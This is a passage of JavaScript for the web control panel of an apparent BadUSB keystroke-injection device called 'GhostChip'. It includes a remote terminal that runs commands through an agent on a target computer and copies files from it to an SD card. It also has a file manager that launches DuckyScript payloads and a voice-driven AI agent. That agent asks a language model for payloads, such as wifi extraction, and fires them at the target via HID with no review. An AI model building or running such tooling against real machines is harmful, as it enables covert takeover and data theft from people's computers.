      if (n > 0) { termPollT = setTimeout(function () { termPoll(n - 1); }, 120); }
      else { termBusy = false; termAppend('[no response — is the agent running?]\n'); }
    })
    .catch(function () { termBusy = false; });
}
function termRun() {
  var inp = $('termInput'); if (!inp) return;
  var cmd = inp.value; if (!cmd.trim()) return;
  if (termBusy) { termAppend('[busy — wait for the previous command]\n'); return; }
  termAppend('$ ' + cmd + '\n');
  termHist.push(cmd); termHistI = termHist.length;
  inp.value = '';
  var t = cmd.trim();
  if (t.toLowerCase().indexOf('/download') === 0) {   // /download <path> → pull file to SD /terminal_files
    var path = t.slice(9).trim();
    if (!path) { termAppend('usage: /download <file path on target>\n'); return; }
    termAppend('[downloading ' + path + '  ->  /terminal_files/ on SD]\n');
    termBusy = true;
    deviceFetch('/term/download?path=' + encodeURIComponent(path), { method: 'POST' })
      .then(function () { setTimeout(function () { termPoll(300); }, 80); })  // allow longer for big files
      .catch(function () { termBusy = false; termAppend('[send failed]\n'); });
    return;
  }
  termBusy = true;
  deviceFetch('/term/run?cmd=' + encodeURIComponent(cmd), { method: 'POST' })
    .then(function () { setTimeout(function () { termPoll(150); }, 80); })   // fast first poll, up to ~18s
    .catch(function () { termBusy = false; termAppend('[send failed]\n'); });
}
function termKey(e) {
  if (e.key === 'Enter') { e.preventDefault(); termRun(); }
  else if (e.key === 'ArrowUp') { e.preventDefault(); if (termHistI > 0) { termHistI--; e.target.value = termHist[termHistI] || ''; } }
  else if (e.key === 'ArrowDown') { e.preventDefault(); if (termHistI < termHist.length) { termHistI++; e.target.value = termHist[termHistI] || ''; } }
}
function termStart() {   // adopt the current seq so we only show output from here on
  fetch(BASE() + '/term/seq', { cache: 'no-store' })
    .then(function (r) { return r.json(); })
    .then(function (s) { termSeq = s.seq; termSetDot(s.cdc); })
    .catch(function () {});
}
function termStop() { if (termPollT) { clearTimeout(termPollT); termPollT = null; } termBusy = false; }
function killAgent() {
  deviceFetch('/agent/kill', { method: 'POST' }).then(function () {
    if (typeof termAppend === 'function' && $('termOut')) termAppend('[kill signal sent — agent stopping]\n');
    if ($('kbStatus')) $('kbStatus').textContent = 'Kill signal sent to agent.';
    if (typeof termSetDot === 'function') termSetDot(false);
    if (typeof kbScrSetDot === 'function') kbScrSetDot(false);
  }).catch(function () {});
}

// ═══════════════════════════════════════════════════
//  🎙️ LIVE KEYBOARD VOICE DICTATION
// ═══════════════════════════════════════════════════
let kbRecognition = null;
let kbSpeechActive = false;
let kbSpeechBuffer = '';

function kbGetSpeechRecognition() {
  const SpeechRec = window.SpeechRecognition || window.webkitSpeechRecognition;
  if (!SpeechRec) return null;
  if (!kbRecognition) {
    kbRecognition = new SpeechRec();
    kbRecognition.continuous = false; // Prevents Android/iOS Chromium audio buffer replay bug
    kbRecognition.interimResults = true;
    kbRecognition.maxAlternatives = 1;

    kbRecognition.onstart = () => {
      const btn = $('kbMicBtn');
      const label = $('kbMicBtnLabel');
      const status = $('kbVoiceStatus');
      if (btn) btn.classList.add('active');
      if (label) label.textContent = 'Listening…';
      if (status) {
        status.textContent = '🎙️ Listening... Speak naturally';
        status.classList.add('listening');
      }
    };

    kbRecognition.onresult = (event) => {
      const mode = $('kbVoiceMode')?.value || 'stream';
      const autoEnter = $('kbVoiceAutoEnter')?.checked || false;

      let interim = '';
      let finalChunk = '';

      for (let i = 0; i < event.results.length; ++i) {
        const res = event.results[i];
        if (res.isFinal) {
          finalChunk += res[0].transcript;
        } else {
          interim += res[0].transcript;
        }
      }

      finalChunk = finalChunk.trim();
      interim = interim.trim();

      // When a speech segment is finalized
      if (finalChunk && !event._handledFinal) {
        event._handledFinal = true;

        if (mode === 'stream') {
          kbProcessSpokenSentence(finalChunk, autoEnter);
        }

        // Add to buffer with single space separation
        if (kbSpeechBuffer) {
          kbSpeechBuffer += ' ' + finalChunk;
        } else {
          kbSpeechBuffer = finalChunk;
        }
      }

      // Update UI live text
      const liveBox = $('kbVoiceLiveText');
      if (liveBox) {
        const base = kbSpeechBuffer;
        liveBox.innerHTML = escHtml(base) + (interim ? (base ? ' ' : '') + `<span class="interim">${escHtml(interim)}</span>` : '');
      }

      const bufferActions = $('kbVoiceBufferActions');
      if (bufferActions) {
        bufferActions.style.display = (mode === 'buffer' && kbSpeechBuffer) ? 'flex' : 'none';
      }
    };

    kbRecognition.onerror = (event) => {
      if (event.error === 'not-allowed') {
        kbSpeechActive = false;
        toast('Microphone access blocked. Please allow mic permissions in browser settings.', 'err');
        kbResetVoiceUI();
      } else if (event.error !== 'no-speech') {
        console.warn('Speech recognition warning:', event.error);
      }
    };

    kbRecognition.onend = () => {
      if (kbSpeechActive) {
        // Auto-restart next clean utterance after brief interval
        setTimeout(() => {
          if (kbSpeechActive && kbRecognition) {
            try {
              kbRecognition.lang = $('kbVoiceLang')?.value || 'en-US';
              kbRecognition.start();
            } catch (_) {}
          }
        }, 80);
      } else {
        kbResetVoiceUI();
      }
    };
  }
  return kbRecognition;
}

function kbToggleSpeech() {
  const rec = kbGetSpeechRecognition();
  if (!rec) {
    toast('Speech Recognition not supported in this browser. Please use Chrome, Edge, or Safari.', 'err');
    return;
  }

  if (kbSpeechActive) {
    kbStopSpeech();
  } else {
    kbStartSpeech();
  }
}

function kbStartSpeech() {
  const rec = kbGetSpeechRecognition();
  if (!rec) return;
  rec.lang = $('kbVoiceLang')?.value || 'en-US';
  kbSpeechActive = true;
  try {
    rec.start();
  } catch (e) {
    // If already active, ignore
  }
}

function kbStopSpeech() {
  kbSpeechActive = false;
  if (kbRecognition) {
    try { kbRecognition.stop(); } catch (_) {}
  }
  kbResetVoiceUI();
}

function kbResetVoiceUI() {
  const btn = $('kbMicBtn');
  const label = $('kbMicBtnLabel');
  const status = $('kbVoiceStatus');
  if (btn) btn.classList.remove('active');
  if (label) label.textContent = 'Voice Dictate';
  if (status) {
    status.textContent = 'Tap mic to speak';
    status.classList.remove('listening');
  }
}

function kbUpdateVoiceMode() {
  const mode = $('kbVoiceMode')?.value || 'stream';
  const bufferActions = $('kbVoiceBufferActions');
  if (bufferActions) {
    bufferActions.style.display = (mode === 'buffer' && kbSpeechBuffer) ? 'flex' : 'none';
  }
}

function kbUpdateVoiceLang() {
  if (kbRecognition && kbSpeechActive) {
    kbRecognition.lang = $('kbVoiceLang')?.value || 'en-US';
  }
}

async function kbProcessSpokenSentence(text, autoEnter = false) {
  if (!text) return;

  // Handle special voice commands
  const lower = text.toLowerCase().trim();
  let script = '';

  if (lower === 'enter' || lower === 'new line' || lower === 'newline') {
    script = 'ENTER';
  } else if (lower === 'backspace' || lower === 'delete') {
    script = 'BACKSPACE';
  } else if (lower === 'tab' || lower === 'next') {
    script = 'TAB';
  } else if (lower === 'space') {
    script = 'SPACE';
  } else if (lower === 'escape') {
    script = 'ESC';
  } else {
    script = 'STRING ' + text + (autoEnter ? '\nENTER' : '');
  }

  $('kbStatus').textContent = 'Voice Sent: ' + text;
  try {
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(script)
    });
  } catch (e) {
    console.error('Speech send error:', e);
  }
}

async function kbSendBufferedSpeech(withEnter = false) {
  if (!kbSpeechBuffer) {
    toast('No speech recorded yet', 'warn');
    return;
  }
  const script = 'STRING ' + kbSpeechBuffer + (withEnter ? '\nENTER' : '');
  toast('Typing spoken text via HID…', 'warn', 2000);
  try {
    await deviceFetch('/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'duckyscript=' + encodeURIComponent(script)
    });
    toast('Spoken text typed successfully ✓');
    kbClearSpeechBuffer();
  } catch (e) {
    toast('Error sending keystrokes: ' + e.message, 'err');
  }
}

function kbClearSpeechBuffer() {
  kbSpeechBuffer = '';
  const liveBox = $('kbVoiceLiveText');
  if (liveBox) liveBox.innerHTML = '';
  const bufferActions = $('kbVoiceBufferActions');
  if (bufferActions) bufferActions.style.display = 'none';
}



// ═══════════════════════════════════════════════════
//  FILE MANAGER
// ═══════════════════════════════════════════════════

var fmCurrentPath = '/';
var fmSelectedFile = null;
var fmRunBusy = false;

function fmBase() {
  const b = BASE();
  if (b === '') return location.origin;
  return b || 'http://192.168.4.1';
}

async function fmFetch(path) {
  const url = getProxyUrl(fmBase() + path);
  try {
    return await fetch(url, {
      headers: { 'Accept': '*/*', 'Referer': fmBase() + '/file-manager' }
    });
  } catch (e) {
    return new Promise((resolve, reject) => {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', url, true);
      xhr.setRequestHeader('Accept', '*/*');
      xhr.onload = () => resolve({ ok: xhr.status < 400, status: xhr.status, text: async () => xhr.responseText, json: async () => JSON.parse(xhr.responseText) });
      xhr.onerror = () => reject(new Error('Network error'));
      xhr.timeout = 8000; xhr.ontimeout = () => reject(new Error('Timeout'));
      xhr.send();
    });
  }
}

async function fmFetchPost(path) {
  const url = fmBase() + path;
  const crossOrigin = new URL(url).origin !== location.origin;
  const opts = crossOrigin
    ? { method: 'POST', mode: 'no-cors', body: null }
    : { method: 'POST', headers: { 'Accept': '*/*' }, body: null };
  return fetch(url, opts);
}

async function fmNavigate(path) {
  fmCurrentPath = path;
  fmSelectedFile = null;
  fmRenderBreadcrumb(path);
  await fmLoadList(path);
}

function fmRefresh() { fmNavigate(fmCurrentPath); }

function fmUp() {
  if (fmCurrentPath === '/') return;
  const parent = fmCurrentPath.split('/').filter(Boolean).slice(0, -1).join('/');
  fmNavigate(parent ? '/' + parent : '/');
}

function fmRenderBreadcrumb(path) {
  const parts = path.split('/').filter(p => p);
  let crumbs = [{ label: '⌂ root', path: '/' }];
  let built = '';
  parts.forEach(p => { built += '/' + p; crumbs.push({ label: p, path: built }); });
  const bc = $('fmBreadcrumb');
  if (!bc) return;
  bc.innerHTML = crumbs.map((c, i) =>
    '<span class="fm-crumb' + (i === crumbs.length - 1 ? ' active' : '') + '" onclick="fmNavigate(\'' + c.path.replace(/'/g, "\\'") + '\')">' + escHtml(c.label) + '</span>'
  ).join('<span class="fm-sep">›</span>');
}

async function fmLoadList(path) {
  const list = $('fmList');
  if (!list) return;
  list.innerHTML = '<div class="skeleton"></div><div class="skeleton"></div><div class="skeleton"></div>';
  try {
    const r = await fmFetch('/fm/list?path=' + encodeURIComponent(path));
    const text = await r.text();
    let data;
    try { data = JSON.parse(text); } catch { data = []; }
    const items = Array.isArray(data) ? data : (data.files || data.entries || []);
    if (!items.length) { list.innerHTML = '<div class="empty-state">Empty folder</div>'; return; }
    items.sort((a, b) => {
      const aD = a.dir === true || a.type === 'dir' || a.isDir || a.directory;
      const bD = b.dir === true || b.type === 'dir' || b.isDir || b.directory;
      if (aD && !bD) return -1; if (!aD && bD) return 1;
      return (a.name || '').localeCompare(b.name || '');
    });
    list.innerHTML = items.map(item => {
      const isDir = item.dir === true || item.type === 'dir' || item.isDir || item.directory;
      const name = item.name || item.filename || '';
      const size = item.size != null ? fmFormatSize(item.size) : '';
      const iPath = (path === '/' ? '' : path) + '/' + name;
      const sp = iPath.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
      const sn = name.replace(/\\/g, '\\\\').replace(/'/g, "\\'");
      const icon = isDir
        ? '<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z"/></svg>'
        : fmFileIcon(name);
      return '<div class="fm-item' + (isDir ? ' fm-dir' : '') + '" onclick="' + (isDir ? 'fmNavigate(\'' + sp + '\')' : 'fmSelectFile(\'' + sp + '\',\'' + sn + '\',false,this)') + '">' +
        '<div class="fm-item-icon">' + icon + '</div>' +
        '<div class="fm-item-info"><div class="fm-item-name">' + escHtml(name) + '</div>' + (!isDir && size ? '<div class="fm-item-size">' + size + '</div>' : '') + '</div>' +
        (isDir ? '<span class="fm-arrow">›</span>' : '') + '</div>';
    }).join('');
  } catch (e) {
    list.innerHTML = '<div class="empty-state">Failed to load — check connection<br><small style="opacity:.6">' + escHtml(e.message) + '</small></div>';
    toast('FM: Load failed', 'err');
  }
}

function fmFileIcon(name) {
  const ext = (name.split('.').pop() || '').toLowerCase();
  if (['txt', 'ducky', 'ds', 'ps1', 'sh', 'bat', 'py'].includes(ext))
    return '<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 00-2 2v16a2 2 0 002 2h12a2 2 0 002-2V8z"/><polyline points="14 2 14 8 20 8"/><line x1="16" y1="13" x2="8" y2="13"/><line x1="16" y1="17" x2="8" y2="17"/></svg>';
  return '<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="2"><path d="M13 2H6a2 2 0 00-2 2v16a2 2 0 002 2h12a2 2 0 002-2V9z"/><polyline points="13 2 13 9 20 9"/></svg>';
}

function fmFormatSize(bytes) {
  if (bytes < 1024) return bytes + ' B';
  if (bytes < 1048576) return (bytes / 1024).toFixed(1) + ' KB';
  return (bytes / 1048576).toFixed(1) + ' MB';
}

function fmSelectFile(path, name, isDir, el) {
  fmSelectedFile = { path, name, isDir };
  document.querySelectorAll('.fm-item').forEach(e => e.classList.remove('fm-selected'));
  document.querySelectorAll('.fm-file-actions').forEach(e => e.remove());
  if (el) el.classList.add('fm-selected');
  if (!el) return;
  const actions = document.createElement('div');
  actions.className = 'fm-file-actions';
  const isTxt = name.toLowerCase().endsWith('.txt') || name.toLowerCase().endsWith('.ducky') || name.toLowerCase().endsWith('.ds');
  actions.innerHTML =
    (isTxt ? '<button class="fm-inline-btn" onclick="event.stopPropagation(); fmEditSelected()">Edit</button>' : '') +
    '<button class="fm-inline-btn fm-inline-run" onclick="event.stopPropagation(); fmRunSelected()">Run</button>' +
    '<button class="fm-inline-btn" onclick="event.stopPropagation(); fmDownloadSelected()">⬇ Save</button>' +
    '<button class="fm-inline-btn fm-inline-del" style="color:#ff4444; border-color:#ff4444;" onclick="event.stopPropagation(); fmDeleteSelected()">Delete</button>';
  el.appendChild(actions);
}

function fmClearSelection() {
  fmSelectedFile = null;
  document.querySelectorAll('.fm-item').forEach(e => e.classList.remove('fm-selected'));
  document.querySelectorAll('.fm-file-actions').forEach(e => e.remove());
}

async function fmRunSelected() {
  if (!fmSelectedFile || fmRunBusy) return;
  fmRunBusy = true;
  try {
    if (fmSelectedFile.path.startsWith('/Vault/')) {
      const r = await fmFetch('/fm/download?path=' + encodeURIComponent(fmSelectedFile.path));
      const text = await r.text();
      if (text.startsWith('ENC:')) {
        const decrypted = decryptVault(text.substring(4));
        await deviceFetch('/', {
          method: 'POST',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body: 'duckyscript=' + encodeURIComponent(decrypted)
        });
        toast('Encrypted script running: ' + fmSelectedFile.name + ' ✓');
        fmClearSelection();
        fmRunBusy = false;
        return;
      }
    }
    
    await fmFetchPost('/fm/run?path=' + encodeURIComponent(fmSelectedFile.path));
    toast('Script running: ' + fmSelectedFile.name + ' ✓');
    fmClearSelection();
  } catch (e) {
    toast('Run sent. Check device status.', 'warn');
    fmClearSelection();
  } finally {
    fmRunBusy = false;
  }
}

async function fmDeleteSelected() {
  if (!fmSelectedFile) return;
  const { path, name, isDir } = fmSelectedFile;
  if (!confirm(`Are you sure you want to delete ${isDir ? 'folder' : 'file'} "${name}"?`)) return;
  
  try {
    await fmFetchPost('/fm/delete?path=' + encodeURIComponent(path));
    toast('Deleted: ' + name + ' ✓');
    fmClearSelection();
    await fmLoadList(fmCurrentPath);
  } catch (e) {
    toast('Delete failed: ' + e.message, 'err');
  }
}

async function abortScript() {
  try {
    await deviceFetch('/abort', { method: 'POST' });
    toast('Abort signal sent', 'warn');
  } catch (e) {
    toast('Failed to abort: ' + e.message, 'err');
  }
}

// ─── Edit file from File Manager ───
var fmEditingPath = null; // tracks currently edited device file path

async function fmEditSelected() {
  if (!fmSelectedFile) return;
  const { path, name } = fmSelectedFile;
  toast('Loading ' + name + '…', 'warn', 3000);
  try {
    // Use fmFetch which already handles cross-origin correctly
    const r = await fmFetch('/fm/download?path=' + encodeURIComponent(path));
    let text = await r.text();
    
    // Auto-decrypt if it's a Vault file
    if (text.startsWith('ENC:')) {
      toast('Decrypting secure Vault file...', 'ok');
      text = decryptVault(text.substring(4));
    }
    
    // Load into editor
    $('editor').value = text;
    updateLines();
    localStorage.setItem('gc_script', text);
    $('fileName').textContent = name;
    // Track editing path for quick-save
    fmEditingPath = path;
    setEditorEditMode(name, path);
    // Navigate to editor
    const scriptNav = document.querySelectorAll('.nav-item')[0];
    if (scriptNav) goPage('scripts', scriptNav);
    closeTool('filemanager');
    toast('Editing ' + name + ' — make changes then SAVE ✓');
  } catch (e) {
    toast('Could not load file: ' + e.message, 'err');
  }
}

function setEditorEditMode(name, path) {
  // Show edit mode indicator in toolbar
  let badge = $('editModeBadge');
  if (!badge) {
    badge = document.createElement('div');
    badge.id = 'editModeBadge';
    badge.className = 'edit-mode-badge';
    const toolbar = document.querySelector('.editor-toolbar');
    if (toolbar) toolbar.appendChild(badge);
  }
  badge.innerHTML = '<span class="edit-mode-dot"></span><span class="edit-mode-label">EDIT: ' + escHtml(name) + '</span><button class="edit-mode-clear" onclick="clearEditorEditMode()" title="Exit edit mode">✕</button>';
  badge.style.display = 'flex';
}

function clearEditorEditMode() {
  fmEditingPath = null;
  const badge = $('editModeBadge');
  if (badge) badge.style.display = 'none';
}

async function fmSaveEditBack() {
  if (!fmEditingPath) { showSaveModal(); return; }
  let script = $('editor').value;
  if (!script.trim()) { toast('Editor is empty', 'warn'); return; }
  
  // Auto-encrypt if saving to Vault
  if (fmEditingPath.startsWith('/Vault/')) {
    script = 'ENC:' + encryptVault(script);
  }
  
  const name = fmEditingPath.split('/').pop();
  const folder = fmEditingPath.substring(0, fmEditingPath.lastIndexOf('/')) || '/';
  const btn = $('runBtn'); // disable execute btn while saving
  toast('Saving back to ' + fmEditingPath + '…', 'warn', 3000);
  try {
    const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent(folder);
    const crossOrigin = new URL(uploadUrl).origin !== location.origin;
    const blob = new Blob([script], { type: 'text/plain' });
    const file = new File([blob], name, { type: 'text/plain' });
    const fd = new FormData();
    fd.append('file', file, name);
    const opts = crossOrigin
      ? { method: 'POST', mode: 'no-cors', body: fd }
      : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };
    await fetch(uploadUrl, opts);
    toast('Saved → ' + fmEditingPath + ' ✓');
    // If the user was trying to star — re-open fav modal with path linked
    if (window._afterSaveOpenFav) {
      window._afterSaveOpenFav = false;
      window._pendingFavDevicePath = fmEditingPath;
      setTimeout(() => {
        $('addFavModal').style.display = 'flex';
        showFavForm(fmEditingPath);
      }, 400);
    }
  } catch (e) {
    toast('Save sent — verify in File Manager', 'warn', 4000);
  }
}

function fmDownloadSelected() {
  if (!fmSelectedFile) return;
  const url = fmBase() + '/fm/download?path=' + encodeURIComponent(fmSelectedFile.path);
  const isMobile = /Android|iPhone|iPad|iPod/i.test(navigator.userAgent);
  if (isMobile) {
    const opened = window.open(url, '_blank', 'noopener');
    if (!opened) location.href = url;
    toast('Opening download: ' + fmSelectedFile.name + '...');
    return;
  }
  const a = document.createElement('a');
  a.href = url; a.download = fmSelectedFile.name; a.target = '_blank';
  document.body.appendChild(a); a.click(); document.body.removeChild(a);
  toast('Downloading ' + fmSelectedFile.name + '...');
}

function fmUploadClick() { if ($('fmUploadInput')) $('fmUploadInput').click(); }

async function fmHandleUpload(event) {
  const files = Array.from(event.target.files);
  if (!files.length) return;
  const uploadUrl = fmBase() + '/fm/upload?path=' + encodeURIComponent(fmCurrentPath);
  const crossOrigin = new URL(uploadUrl).origin !== location.origin;
  for (const file of files) {
    toast('Uploading ' + file.name + '...', 'warn', 4000);
    try {
      const fd = new FormData();
      fd.append('file', file, file.name);
      const opts = crossOrigin
        ? { method: 'POST', mode: 'no-cors', body: fd }
        : { method: 'POST', headers: { 'Accept': '*/*' }, body: fd };
      await fetch(uploadUrl, opts);
      toast('Uploaded ' + file.name + ' ✓');
    } catch (e) {
      toast('Upload sent. Refreshing folder...', 'warn', 2500);
    }
  }
  event.target.value = '';
  await fmLoadList(fmCurrentPath);
}

setTimeout(() => {
  const dz = $('fmDropzone');
  if (!dz) return;
  dz.addEventListener('dragover', e => { e.preventDefault(); dz.classList.add('drag'); });
  dz.addEventListener('dragleave', () => dz.classList.remove('drag'));
  dz.addEventListener('drop', e => {
    e.preventDefault(); dz.classList.remove('drag');
    const files = Array.from(e.dataTransfer.files);
    if (!files.length) return;
    const dt = new DataTransfer();
    files.forEach(f => dt.items.add(f));
    $('fmUploadInput').files = dt.files;
    fmHandleUpload({ target: $('fmUploadInput') });
  });
}, 800);

function fmShowMkdir() { if ($('fmMkdirForm')) { $('fmMkdirForm').style.display = 'block'; setTimeout(() => $('fmMkdirName') && $('fmMkdirName').focus(), 100); } }
function fmHideMkdir() { if ($('fmMkdirForm')) { $('fmMkdirForm').style.display = 'none'; if ($('fmMkdirName')) $('fmMkdirName').value = ''; } }

async function fmCreateFolder() {
  const name = $('fmMkdirName') ? $('fmMkdirName').value.trim() : '';
  if (!name) { toast('Enter a folder name', 'warn'); return; }
  const folderPath = (fmCurrentPath === '/' ? '' : fmCurrentPath) + '/' + name;
  try {
    await fmFetchPost('/fm/mkdir?path=' + encodeURIComponent(folderPath));
    toast('Folder created: ' + name + ' ✓');
    fmHideMkdir();
    await fmLoadList(fmCurrentPath);
  } catch (e) { toast('Create failed: ' + e.message, 'err'); }
}

// ═══════════════════════════════════════════════════
//  AI ASSISTANT AGENT
// ═══════════════════════════════════════════════════
var assistRecog = null;
var assistListening = false;
var assistOS = 'windows';

function setAssistOS(os, btn) {
  assistOS = os;
  btn.parentElement.querySelectorAll('.os-btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
  toast('Target: ' + os.toUpperCase());
}

function stopAssistant() {
  if (window.speechSynthesis) window.speechSynthesis.cancel();
  if (assistRecog) {
    assistRecog.onend = null; // Prevent auto-restart
    assistRecog.stop();
  }
  assistListening = false;
  $('assistMicBtn').classList.remove('listening');
  $('assistStatus').textContent = 'Tap to speak';
}

function clearAssistantChat() {
  const chat = $('assistantChat');
  if (chat) chat.innerHTML = '<div class="chat-msg bot">Chat cleared. How can I help you next?</div>';
  if ($('assistScript')) $('assistScript').value = '';
}

function toggleAssistantVoice() {
  const SpeechRecognition = window.SpeechRecognition || window.webkitSpeechRecognition;
  if (!SpeechRecognition) {
    toast('Speech recognition not supported', 'err');
    return;
  }

  if (assistListening && assistRecog) {
    assistRecog.stop();
    return;
  }

  assistRecog = new SpeechRecognition();
  assistRecog.lang = 'en-US';
  assistRecog.interimResults = false;
  assistRecog.continuous = false;

  const btn = $('assistMicBtn');
  const status = $('assistStatus');

  assistRecog.onstart = () => {
    assistListening = true;
    btn.classList.add('listening');
    status.textContent = 'Listening...';
    if (window.speechSynthesis) window.speechSynthesis.cancel();
  };

  assistRecog.onresult = (e) => {
    const text = e.results[0][0].transcript;
    addChatMsg('user', text);
    processAssistantRequest(text);
  };

  assistRecog.onerror = (err) => {
    assistListening = false;
    btn.classList.remove('listening');
    status.textContent = 'Tap to speak';
    if (err.error !== 'no-speech') toast('Mic error: ' + err.error, 'err');
  };

  assistRecog.onend = () => {
    assistListening = false;
    btn.classList.remove('listening');
    if (status.textContent === 'Listening...') status.textContent = 'Tap to speak';
  };

  assistRecog.start();
}

function addChatMsg(role, text) {
  const chat = $('assistantChat');
  if (!chat) return;
  const msg = document.createElement('div');
  msg.className = 'chat-msg ' + role;
  msg.textContent = text;
  chat.appendChild(msg);
  chat.scrollTop = chat.scrollHeight;
}

async function processAssistantRequest(query) {
  const apiKey = OPENROUTER_KEY || localStorage.getItem('gc_openrouter_key') || '';
  if (!apiKey) {
    addChatMsg('bot', 'Please save your OpenRouter API key in Settings → OpenRouter API Key first.');
    speakAssistant('Please save your OpenRouter API key in Settings first.', false);
    return;
  }

  try {
    const res = await fetch('https://openrouter.ai/api/v1/chat/completions', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': 'Bearer ' + apiKey,
        'HTTP-Referer': window.location.href,
        'X-Title': 'GhostChip AI Agent'
      },
      body: JSON.stringify({
        model: AGENT_MODEL,
        messages: [
          {
            role: 'system',
            content: `You are the GhostChip AI Agent. Target OS: ${assistOS}.
            1. If the user asks a general question (e.g. "what is python", "who are you"), answer briefly as an expert. Set "script" to null.
            2. If the user asks for a technical action or HID payload (e.g. "open notepad", "extract wifi"), provide a short text response AND the DuckyScript for ${assistOS}.
            You MUST respond in JSON: {"text": "verbal reply", "script": "duckyscript or null"}.
            DUCKYSCRIPT RULES (STRICTLY FOLLOW):
            - Use: DELAY, STRING, ENTER, GUI, ALT, CTRL, SHIFT, TAB, SPACE, UP, DOWN, LEFT, RIGHT, REM, F1-F12, CAPSLOCK.
            - GUI KEY RULE — CRITICAL: When GUI is combined with a letter, the letter MUST be lowercase. Examples: "GUI r" (opens Run on Windows), "GUI x" (Win+X), "GUI d" (show desktop). NEVER write "GUI R", "GUI X", "GUI D" — uppercase letter after GUI will FAIL.
            - Use "GUI" for the Windows key (Windows) or Command key (Mac). "GUI SPACE" for Mac Spotlight. "GUI r" for Windows Run dialog.
            - ALWAYS add DELAY 2000 after each action line in DuckyScript.
            Text replies must be under 100 words.`
          },
          { role: 'user', content: query }
        ],
        temperature: 0.2,
        response_format: { type: "json_object" }
      })
    });

    const data = await res.json();
    if (!res.ok) throw new Error(data.error?.message || 'API Error');

    const reply = JSON.parse(data.choices[0].message.content);

    addChatMsg('bot', reply.text);

    if (reply.script) {
      $('assistScript').value = reply.script;
      toast('Agent executing script...', 'ok');
      deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(reply.script)
      });
      // For scripts, maybe don't auto-listen immediately to avoid loop, but let's try it.
      speakAssistant(reply.text, true);
    } else {
      speakAssistant(reply.text, true);
    }

    $('assistStatus').textContent = 'Tap to speak';
  } catch (e) {
    addChatMsg('bot', 'Error: ' + e.message);
    speakAssistant('I encountered an error.', true);
    $('assistStatus').textContent = 'Tap to speak';
  }
}

function speakAssistant(text, autoListen = false) {
  if (!window.speechSynthesis) return;
  const utterance = new SpeechSynthesisUtterance(text);
  utterance.rate = 1.0;
  utterance.pitch = 1.1;

  utterance.onend = () => {
    // Only auto-listen if we are still in the assistant tool
    const panel = $('tool-assistant');
    if (autoListen && panel && panel.style.display !== 'none') {
      setTimeout(() => {
        if (!assistListening) toggleAssistantVoice();
      }, 300);
    }
  };

  window.speechSynthesis.speak(utterance);
}

function copyAssistant() {
  const s = $('assistScript').value;
  if (!s) return;
  navigator.clipboard.writeText(s).then(() => toast('Copied ✓'));
}

function simulateAssistant() {
  const s = $('assistScript').value;
  if (!s) return;
  $('editor').value = s;
  simulatePayload();
}

// ─── Favourites Tool App ───
var toolFavCurrentFilter = 'all';

function filterToolFavs(tag, btn) {
  toolFavCurrentFilter = tag;
  document.querySelectorAll('#toolFavsFilter .fav-filter-btn').forEach(b => b.classList.remove('active'));
  if (btn) btn.classList.add('active');
  renderToolFavGrid();
}

async function renderToolFavGrid() {
  const grid = $('toolFavGrid');
  if (!grid) return;

  grid.innerHTML = '<div class="fav-empty"><span class="spin"></span> Loading...</div>';

  const list = await loadFavsFromDeviceDirectories(toolFavCurrentFilter);

  if (!list.length) {
    grid.innerHTML = '<div class="fav-empty">' +
      (toolFavCurrentFilter === 'all' ? 'No favourites yet on device.' : 'No ' + toolFavCurrentFilter + ' favourites yet.') +
      '</div>';
    return;
  }

  grid.innerHTML = list.map(fav => {
    const m = TAG_META[fav.tag] || TAG_META.custom;
    const fileName = fav.devicePath ? fav.devicePath.split('/').pop() : (fav.name || 'script.txt');
    const pathHtml = fav.devicePath
      ? `<div class="fav-device-path" title="${escHtml(fav.devicePath)}"><svg viewBox="0 0 24 24" width="11" height="11" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 19a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h5l2 3h9a2 2 0 0 1 2 2z"/></svg><span class="fav-path-text">${escHtml(fav.devicePath)}</span></div>`
      : '';
    const metaText = `Device File`;
    return `<div class="fav-card ${m.cls} pro-ai-card" id="tool-fav-${fav.id}" style="padding:14px; display:flex; flex-direction:column; gap:10px; background:var(--s2); border:1px solid rgba(255,170,0,0.25); border-radius:12px;">
      <div class="fav-card-top" style="display:flex; justify-content:space-between; align-items:center;">
        <span class="fav-tag-badge ${m.cls}" style="display:flex; align-items:center; gap:5px; font-size:0.68rem; font-weight:700;">${m.emoji} <span>${m.label.toUpperCase()}</span></span>
      </div>
      <div class="fav-card-name" onclick="runFavDirectly('${fav.id}')" style="cursor:pointer; font-weight:700; font-size:0.95rem; color:var(--white); font-family:var(--mono);">${escHtml(fileName)}</div>
      <div class="fav-card-meta" style="font-family:var(--mono); font-size:0.7rem; color:var(--dim);">${metaText}</div>
      ${pathHtml}
      <div style="display:flex; gap:6px; margin-top:auto;">
        <button class="btn btn-primary" onclick="event.stopPropagation();runFavDirectly('${fav.id}')" style="flex:1; padding:8px 12px; font-size:0.75rem; background: linear-gradient(135deg, #ffaa00, #ff8800); color:#000; display:flex; align-items:center; justify-content:center; gap:6px;" title="Execute directly from memory card">
          <svg viewBox="0 0 24 24" width="13" height="13" fill="currentColor"><polygon points="5 3 19 12 5 21 5 3"/></svg>
          <span>Run Payload</span>
        </button>
      </div>
    </div>`;
  }).join('');
}

// ─── Password Vault Tool App ───
var vaultEntries = [];

async function initVaultApp() {
